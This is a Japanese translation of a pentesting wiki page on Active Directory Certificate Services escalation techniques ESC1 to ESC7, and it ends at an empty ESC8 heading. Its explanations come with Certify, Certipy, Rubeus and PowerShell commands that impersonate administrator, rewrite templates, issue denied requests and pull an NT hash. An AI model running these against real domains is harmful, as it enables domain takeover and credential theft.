# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>AD CSドメイン権限昇格

{{#include ../../../banners/hacktricks-training.md}}


**投稿の権限昇格手法に関するセクションの概要です：**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>誤設定された証明書テンプレート - ESC1

### <span class="translation-source-anchor" id="explanation"></span>解説

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>誤設定された証明書テンプレート - ESC1の解説

- **エンタープライズCAによって、低権限ユーザーに登録権限が付与されている。**
- **管理者の承認は不要。**
- **権限を持つ担当者の署名は不要。**
- **証明書テンプレートのセキュリティ記述子の権限が過剰に許可されており、低権限ユーザーが登録権限を取得できる。**
- **証明書テンプレートでは、認証を可能にするEKUが定義されている：**
  - Client Authentication（OID 1.3.6.1.5.5.7.3.2）、PKINIT Client Authentication（1.3.6.1.5.2.3.4）、Smart Card Logon（OID 1.3.6.1.4.1.311.20.2.2）、Any Purpose（OID 2.5.29.37.0）などの拡張キー使用法（EKU）識別子、またはEKUなし（SubCA）が含まれる。
- **証明書テンプレートにより、要求者が証明書署名要求（CSR）にsubjectAltNameを含めることが許可されている：**
  - Active Directory（AD）では、証明書にsubjectAltName（SAN）が存在する場合、本人確認においてSANが優先されます。つまり、CSRでSANを指定すれば、任意のユーザー（たとえばドメイン管理者）になりすますための証明書を要求できます。要求者がSANを指定できるかどうかは、証明書テンプレートのADオブジェクトにある`mspki-certificate-name-flag`プロパティで示されます。このプロパティはビットマスクであり、`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`フラグが存在すると、要求者によるSANの指定が許可されます。

> [!CAUTION]
> これらの設定から分かるのは、ESC1テンプレートの候補であり、なりすまし経路が完成していることではありません。対象のプリンシパルがそのテンプレートを公開しているCAに登録できること、CAへの登録が許可されていること、発行された証明書が認証エンドポイントの強力なSIDマッピング規則を満たすことを確認してください。パッチ適用済みの最新KDCでは、証明書のSIDが対象と一致しない場合、要求されたUPNが拒否されることがあります；[Microsoftの証明書マッピングに関するガイダンス](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)を参照してください。

**Domain Computers**に登録権限が付与されている場合、元のユーザーが登録できなくても、事前に準備したコンピューターIDが対象となることがあります。コンピューターのプリンシパルの権限は、個別に評価してください。要求を行う前に`msPKI-Minimal-Key-Size`を確認してください。テンプレートで4096ビットRSAキーが必要な場合、クライアントのデフォルトである2048ビットキーは拒否されます。要求に対象SIDを指定すればSIDの不一致に対処できる場合がありますが、それはCAとKDCが生成された証明書とマッピングを受け入れる場合に限られます。テンプレートフラグもEnroll ACEも、それだけではそのことを証明しません。

この機能は、製品や展開サービスがHTTPS証明書またはホスト証明書をオンデマンドで生成できるようにするため、あるいは十分な理解がないために有効化されることがあります。

このオプションを指定して証明書を作成すると警告が表示されますが、既存の証明書テンプレート（たとえば `WebServer` テンプレートを `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` が有効なテンプレート）を複製し、認証 OID を含むように変更した場合は警告が表示されないことが注記されています。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>悪用

**脆弱な証明書テンプレートを見つける**には、次を実行します。

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

**この脆弱性を悪用して管理者になりすます**には、次を実行します。

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

生成された**証明書を`.pfx`** 形式に変換し、再度 Rubeus または certipy を使用して**認証**できます。<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Windows バイナリの「Certreq.exe」と「Certutil.exe」を使用して PFX を生成できます。https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

AD フォレストの構成スキーマ内にある証明書テンプレートのうち、承認や署名が不要で、クライアント認証またはスマートカードログオンの EKU を持ち、`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` フラグが有効なものは、次の LDAP クエリを実行することで列挙できます。

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>設定に問題のある証明書テンプレート - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>解説

2つ目の悪用シナリオは、1つ目のシナリオの変形です。

1. エンタープライズ CA によって、低い権限を持つユーザーに登録権限が付与されている。
2. 管理者の承認要件が無効になっている。
3. 許可された署名の要件が省略されている。
4. 証明書テンプレートのセキュリティ記述子のアクセス許可が過剰で、低い権限を持つユーザーに証明書の登録権限が付与されている。
5. **証明書テンプレートに Any Purpose EKU が含まれるか、EKU が設定されていない。**

**Any Purpose EKU** を使うと、攻撃者はクライアント認証、サーバー認証、コード署名など、**あらゆる目的**の証明書を取得できます。このシナリオの悪用には、**ESC3 で使われる手法**を使用できます。

**EKU が設定されていない**証明書は下位 CA 証明書として機能し、**あらゆる目的**に悪用できるほか、**新しい証明書への署名にも使用できます**。したがって、攻撃者は下位 CA 証明書を利用して、新しい証明書に任意の EKU やフィールドを指定できます。

ただし、下位 CA が既定の設定である **`NTAuthCertificates`** オブジェクトによって信頼されていない場合、**ドメイン認証**用に作成した新しい証明書は機能しません。それでも、攻撃者は**任意の EKU**と任意の証明書値を持つ新しい証明書を作成できます。これらは幅広い目的（コード署名、サーバー認証など）に**悪用**される可能性があり、SAML、AD FS、IPSec など、ネットワーク内の他のアプリケーションにも重大な影響を及ぼす可能性があります。<sup>[[6]](#references)</sup>

AD フォレストの構成スキーマ内でこのシナリオに該当するテンプレートを列挙するには、次の LDAP クエリを実行します。

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>設定に問題のある登録エージェントテンプレート - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>解説

最初と2番目のシナリオに似ていますが、**悪用**するのは、**異なるEKU**（Certificate Request Agent）と**異なるテンプレート2つ**です（したがって、要件のセットが2つあります）。

**Certificate Request Agent EKU**（OID 1.3.6.1.4.1.311.20.2.1）は、Microsoft のドキュメントでは**Enrollment Agent**として知られており、プリンシパルが**別のユーザーに代わって** **証明書**を**登録**できるようにします。

**「Enrollment Agent」** はそのような**テンプレート**で登録し、取得した**証明書を使って、別のユーザーに代わり CSR に共同署名します**。次に、**共同署名済みの CSR**を CA に**送信**し、**「代理登録」を許可する** **テンプレート**で登録して、CA は **「別の」ユーザーに属する証明書**を返します。<sup>[[6]](#references)</sup>

**要件 1:**

- Enterprise CA が、低権限ユーザーに登録権限を付与している。
- マネージャーの承認要件が省略されている。
- 承認済み署名の要件がない。
- 証明書テンプレートのセキュリティ記述子の許可範囲が広すぎて、低権限ユーザーに登録権限を付与している。
- 証明書テンプレートに Certificate Request Agent EKU が含まれており、他のプリンシパルに代わって別の証明書テンプレートを要求できる。

**要件 2:**

- Enterprise CA が、低権限ユーザーに登録権限を付与している。
- マネージャーの承認が回避されている。
- バージョン 1 の対象テンプレートでは、新しい詳細な発行ポリシー制御がなくても Enrollment Agent を受け入れる場合があります。バージョン 2 以降では、バージョンだけを理由にテンプレートを除外するのではなく、アプリケーションポリシーの発行要件と承認済み署名を評価してください。
- 証明書テンプレートで定義された EKU によって、ドメイン認証が可能になる。
- Enrollment Agent に対する制限が CA で適用されていない。

対象テンプレートは、選択した CA によって公開され、対象アカウントの登録を許可し、意図したドメイン認証用途に対応している必要もあります。そのアカウントに必要な subject/SAN 属性を確認してください。たとえば、AD から subject のメールアドレスを設定するテンプレートでは、必要な `mail` 値を持たないアカウントには発行できません。Agent 証明書だけでは、これらの対象テンプレートの条件を満たしません。

### <span class="translation-source-anchor" id="abuse-1"></span>悪用

このシナリオの悪用には、[**Certify**](https://github.com/GhostPack/Certify) または [**Certipy**](https://github.com/ly4k/Certipy) を使用できます。<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Enterprise CA によって、**Enrollment Agent 証明書を** **取得できる** **ユーザー**、Enrollment **Agent** の登録が許可されるテンプレート、および Enrollment Agent が代理で操作できる**アカウント**を制限できます。これは、`certsrc.msc` の **スナップイン**を開き、**CAを右クリック**し、**［プロパティ］をクリック**してから、**［Enrollment Agents］タブ**に移動することで実現できます。

ただし、CAの**既定**設定は「**Enrollment Agentsを制限しない**」となっています。管理者がEnrollment Agentsの制限を有効にして「Enrollment Agentsを制限する」に設定しても、既定の構成は依然として非常に寛容です。これにより、**Everyone**が、誰としてでもすべてのテンプレートへの登録を許可されます。

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Certi-BhaiによるWindows専用PowerShell PoC

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai)は、CertifyやCertipyを使わずにESC1とESC2/ESC3を実行します。スクリプトは、`X509Enrollment` COM APIでエクスポート可能な2048ビットRSAキーを作成し、PKCS#10要求を構築して、LDAP経由で最初の`pKIEnrollmentService`を検出し、`CertificateAuthority.Request`を通じて送信し、応答を`Cert:\CurrentUser\My`にインストールし、Base64エンコードされたPFXをエクスポートします。ESC1スクリプトは、攻撃者が選択したUPN SAN（`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`、値`0xb`）を追加します。一方、ESC2/ESC3スクリプトは、最初の証明書を使って代理要求のPKCS#7に署名します。<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

スクリプトは、秘密キーを含む**PFX**のBase64を出力するため、Rubeusで直接使用できます。`[Convert]::ToBase64String($cert.RawData)`に置き換えないでください。`RawData`は公開証明書のみをエンコードするため、PKINIT要求に署名できません。<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>脆弱な証明書テンプレートのアクセス制御 - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**説明**

**証明書テンプレート**の**セキュリティ記述子**は、特定の**ADプリンシパル**がテンプレートに対して持つ**アクセス許可**を定義します。

**攻撃者**が、**以前のセクションで概説されている** **悪用可能な設定ミス**を導入するために、**テンプレート**を**変更**する**権限**を有している場合、**前のセクション**で説明した場合、権限昇格が促進される可能性があります。

証明書テンプレートに適用される主なアクセス許可は次のとおりです。<sup>[[6]](#references)</sup>

- **Owner：** オブジェクトに対する暗黙的な制御を付与し、任意の属性を変更できるようにします。
- **FullControl：** 任意の属性を変更する機能を含め、オブジェクトに対する完全な権限を付与します。
- **WriteOwner：** 攻撃者が制御するプリンシパルに、オブジェクトの所有者を変更できます。
- **WriteDacl：** アクセス制御を変更でき、攻撃者にFullControlを付与する可能性があります。
- **WriteProperty：** 任意のオブジェクトプロパティを編集する権限を付与します。

`CN=Certificate Templates,CN=Public Key Services,CN=Services,...`コンテナーのDACLも確認してください。該当する`CreateChild` ACEが[`pKICertificateTemplate`クラス](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c)にスコープされている場合、または広範なフルコントロールがある場合、新しいテンプレートオブジェクトを作成できる可能性があります。[Microsoftの文書](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44)によると、このコンテナーにはこれらのテンプレートオブジェクトが格納されています。作成が有効かどうかを判断する前に、該当する拒否ACEと継承を確認してください。テンプレートを作成しただけでは、証明書は発行されません。CA がそのテンプレートを公開し、申請者に登録権限があり、認証エンドポイントで証明書が意図した ID にマッピングされる必要があります。

### <span class="translation-source-anchor" id="abuse-2"></span>悪用

テンプレートやその他の PKI オブジェクトに対する編集権限を持つプリンシパルを特定するには、Certify で列挙します:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

前の例と同様の権限昇格の例:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 は、ユーザーが証明書テンプレートに対する書き込み権限を持つ状態です。たとえば、証明書テンプレートの設定を上書きして、ESC1 に脆弱なテンプレートにすることで悪用できます。

登録者によるサブジェクトの指定を許可していても、用途がサーバー認証のみのテンプレートは、それだけではユーザーログオン用のテンプレートではありません。テンプレートを実質的に制御できる権限があれば、攻撃者は証明書を要求する前に、認証用 EKU やアプリケーションポリシーを変更できます。; [Microsoft は、Smartcard Logon EKU のサインイン用途について説明しています](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). CA が変更後のテンプレートを公開していること、申請者が登録できること、承認や署名の要件が満たされていること、そして発行された証明書が意図したアカウントにマッピングされることを確認してください。特に、[Full Enforcement が適用されたパッチ済みドメインコントローラー](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)は、強固なマッピングのない証明書を拒否します。; 要求に対象の UPN を追加しても、この要件は回避できません。

上のパスからわかるように、これらの権限を持つのは`JOHNPC`だけですが、ユーザー`JOHN`には`JOHNPC`への新しい`AddKeyCredentialLink`エッジがあります。この手法は証明書に関連するため、この攻撃も実装しました。それは [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab)として知られています。<sup>[[8]](#references)</sup>ここでは、被害者の NT ハッシュを取得する Certipy の`shadow auto`コマンドを少しだけ紹介します。

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy**では、1 つのコマンドで証明書テンプレートの設定を上書きできます。**デフォルト**では、Certipy は設定を**上書き**し、**ESC1 に脆弱な状態**にします。古い設定を保存するには、**`-save-old`パラメーターを指定することもできます**。これは、攻撃後に設定を**復元**する際に役立ちます。

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>脆弱な PKI オブジェクトのアクセス制御 - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>解説

証明書テンプレートや認証局以外の複数のオブジェクトも含む、ACL に基づく相互接続された関係の広範なネットワークは、AD CS システム全体のセキュリティに影響を及ぼす可能性があります。セキュリティに大きな影響を与え得るオブジェクトには、次のものがあります:

- S4U2Self や S4U2Proxy などの仕組みによって侵害される可能性がある、CA サーバーの AD コンピューターオブジェクト。
- CA サーバーの RPC/DCOM サーバー。
- 特定のコンテナーパス`CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`内にある、すべての子孫 AD オブジェクトまたはコンテナー。このパスには、証明書テンプレートコンテナー、認証局コンテナー、NTAuthCertificates オブジェクト、登録サービスコンテナーなどのコンテナーやオブジェクトが含まれますが、これらに限定されません。

低い権限しか持たない攻撃者が、これらの重要なコンポーネントのいずれかを掌握すると、PKIシステムのセキュリティが損なわれる可能性があります。<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>解説

[**CQure Academyの投稿**](https://cqureacademy.com/blog/enhanced-key-usage)で取り上げられているテーマでは、Microsoftが概説しているように、**`EDITF_ATTRIBUTESUBJECTALTNAME2`** フラグの影響についても触れています。この設定を認証局（CA）で有効にすると、Active Directory®から生成されたものを含む**あらゆる要求**の**サブジェクト代替名**に、**ユーザー定義の値**を含めることができます。その結果、**侵入者**は、ドメイン**認証**用に構成された**任意のテンプレート**を通じて証明書を登録できます。具体的には、標準のUserテンプレートのように、**権限のない**ユーザーによる登録を許可しているテンプレートが該当します。その結果、証明書を取得し、侵入者がドメイン管理者、またはドメイン内の**その他の任意のアクティブなアカウント**として認証できるようになります。<sup>[[9]](#references)</sup>

**注**：`certreq.exe`の`-attrib "SAN:"`引数（「Name Value Pairs」と呼ばれます）を使って、証明書署名要求（CSR）に**代替名**を追加する方法は、ESC1でのSAN悪用手法とは**異なります**。ここでの違いは、**アカウント情報がどのように格納されるか**にあります。拡張機能ではなく、証明書属性に格納されます。

### <span class="translation-source-anchor" id="abuse-3"></span>悪用

この設定が有効かどうかを確認するには、`certutil.exe`を使って次のコマンドを実行できます。

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

この操作では基本的に**リモートレジストリアクセス**を使用するため、別の方法として次の手順もあります。

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

[**Certify**](https://github.com/GhostPack/Certify)や[**Certipy**](https://github.com/ly4k/Certipy)などのツールは、この設定ミスを検出して悪用できます。<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

**ドメイン管理者**権限または同等の権限を持っている場合、任意のワークステーションから次のコマンドを実行して設定を変更できます。

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

環境でこの設定を無効にするには、次のコマンドでフラグを削除します。

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> 2022年5月のセキュリティ更新プログラム以降に新しく発行される**証明書**には、**要求者の`objectSid`プロパティ**を含む**セキュリティ拡張機能**が追加されます。ESC1では、このSIDは指定されたSANから導出されます。一方、**ESC6**では、SIDはSANではなく、**要求者の`objectSid`** と一致します。\
> ESC6を悪用するには、システムがESC10（弱い証明書マッピング）の影響を受けやすく、**新しいセキュリティ拡張機能よりSANが優先される**必要があります。

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>脆弱な認証局アクセス制御 - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>攻撃1

#### <span class="translation-source-anchor" id="explanation-6"></span>解説

認証局のアクセス制御は、CAの操作を管理する一連の権限によって維持されます。これらの権限は、`certsrv.msc`を開き、CAを右クリックして［プロパティ］を選択し、［セキュリティ］タブに移動すると確認できます。また、PSPKIモジュールを使い、次のようなコマンドで権限を列挙できます。

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

これにより、主要な権限である **`ManageCA`** と **`ManageCertificates`** について、それぞれ「CA管理者」と「証明書マネージャー」の役割との対応関係が分かります。<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>悪用

証明機関で **`ManageCA`** 権限を持つと、主体はPSPKIを使用してリモートから設定を操作できます。これには、任意のテンプレートでSANの指定を許可する **`EDITF_ATTRIBUTESUBJECTALTNAME2`** フラグの切り替えも含まれ、これはドメイン昇格の重要な要素です。

PSPKIの**Enable-PolicyModuleFlag**コマンドレットを使えばこのプロセスを簡略化でき、GUIを直接操作せずに変更できます。

**`ManageCertificates`** 権限を持つと、保留中の要求を承認でき、「CA証明書マネージャーの承認」という保護機能を事実上回避できます。

**Certify**と**PSPKI**のモジュールを組み合わせて、証明書の要求、承認、ダウンロードを行えます：

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>攻撃2

#### <span class="translation-source-anchor" id="explanation-7"></span>解説

> [!WARNING]
>  **前述の攻撃**では、**`Manage CA`** 権限を使用して**EDITF_ATTRIBUTESUBJECTALTNAME2**フラグを**有効化**し、**ESC6攻撃**を実行しました。ただし、CAサービス（`CertSvc`）を再起動するまでは効果がありません。ユーザーが`Manage CA`アクセス権を持つ場合、そのユーザーは**サービスを再起動する**ことも許可されています。しかし、**そのユーザーがサービスをリモートから再起動できるという意味ではありません**。さらに、2022年5月のセキュリティ更新プログラムのため、ほとんどのパッチ適用済み環境では**ESC6がそのままでは機能しない可能性があります**。

そのため、ここでは別の攻撃を紹介します。

Perquisites:

- **`ManageCA`権限のみ**
- **`Manage Certificates`** 権限（**`ManageCA`** から付与可能）
- 証明書テンプレート **`SubCA`** が**有効**になっていること（**`ManageCA`** から有効化可能）

この手法は、`Manage CA` _および_ `Manage Certificates` のアクセス権を持つユーザーが**失敗した証明書要求を発行できる**という事実を利用します。**`SubCA`** 証明書テンプレートは**ESC1に対して脆弱**ですが、テンプレートへの登録が可能なのは**管理者のみ**です。したがって、**ユーザー**は **`SubCA`** への登録を**要求**できますが、その要求は**拒否**されます。しかし、その後、マネージャーによって**発行されます**。<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>悪用

ユーザーを新しいオフィサーとして追加することで、自分に **`Manage Certificates`アクセス権を付与**できます。

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

**`SubCA`** テンプレートは、`-enable-template`パラメーターを使って**CAで有効化**できます。既定では`SubCA`テンプレートは有効になっています。

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

この攻撃の前提条件を満たしている場合、まず **`SubCA`テンプレートに基づく証明書を要求**します。

**この要求は拒否されます**が、秘密鍵を保存し、要求 ID を控えておきます。

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

**`Manage CA`と`Manage Certificates`** の権限があれば、`ca`コマンドと`-issue-request <request ID>`パラメーターを使って、**失敗した証明書要求を発行**できます。

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

最後に、`req`コマンドと`-retrieve <request ID>`パラメーターを使って、**発行された証明書を取得**します。

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>攻撃 3 – Manage Certificates の拡張機能の悪用（SetExtension）

#### <span class="translation-source-anchor" id="explanation-8"></span>解説

従来型の ESC7 の悪用（EDITF 属性の有効化や保留中の要求の承認）に加えて、**Certify 2.0**により、Enterprise CA 上の*Manage Certificates*（別名**Certificate Manager / Officer**）ロールだけで実行できる、まったく新しい手法が明らかになりました。<sup>[[3]](#references)</sup>

`ICertAdmin::SetExtension` RPC メソッドは、*Manage Certificates*を持つ任意のプリンシパルが実行できます。このメソッドは従来、正規の CA が**保留中の**要求の拡張機能を更新するために使用していましたが、攻撃者はこれを悪用し、承認待ちの要求に**既定以外の証明書拡張機能を追加**できます（たとえば、`1.1.1.1`のようなカスタムの Certificate Issuance Policy OID）。

対象のテンプレートでその拡張機能の**既定値が定義されていない**ため、最終的に要求が発行されても、CA は攻撃者が指定した値で上書きしません。そのため、発行された証明書には攻撃者が選んだ拡張機能が含まれ、次のような悪用が可能です。

* 他の脆弱なテンプレートの Application / Issuance Policy 要件を満たす（権限昇格につながる）。
* 証明書に追加の EKU やポリシーを注入し、サードパーティーシステムで想定外の信頼を得る。

つまり、以前は ESC7 の「権限が弱い」側と見なされていた*Manage Certificates*を、CA の設定を変更したり、より制限の厳しい*Manage CA*権限を必要としたりすることなく、完全な権限昇格や長期的な永続化に利用できるようになりました。

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Certify 2.0 でこの手法を悪用する

1. ***保留中*の状態になる証明書要求を送信します。** マネージャーの承認を必要とするテンプレートを使えば、この状態にできます。
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. 新しい`manage-ca`コマンドを使って、**保留中の要求にカスタム拡張機能を追加**します。
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   テンプレートに Certificate Issuance Policies 拡張機能があらかじめ定義されていない場合、上記の値は発行後も保持されます。

3. **要求を発行**します（自分のロールに*Manage Certificates*の承認権限もある場合）。または、オペレーターによる承認を待ちます。発行されたら、証明書をダウンロードします。
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. これにより、発行された証明書には悪意のある Issuance Policy OID が含まれ、後続の攻撃（例：ESC13、ドメインの権限昇格など）に利用できます。

> 注：同じ攻撃は、`ca`コマンドと`-set-extension`パラメーターを使って、Certipy ≥ 4.7 でも実行できます。

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>AD CS HTTP エンドポイントへの NTLM リレー – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>解説

> [!TIP]
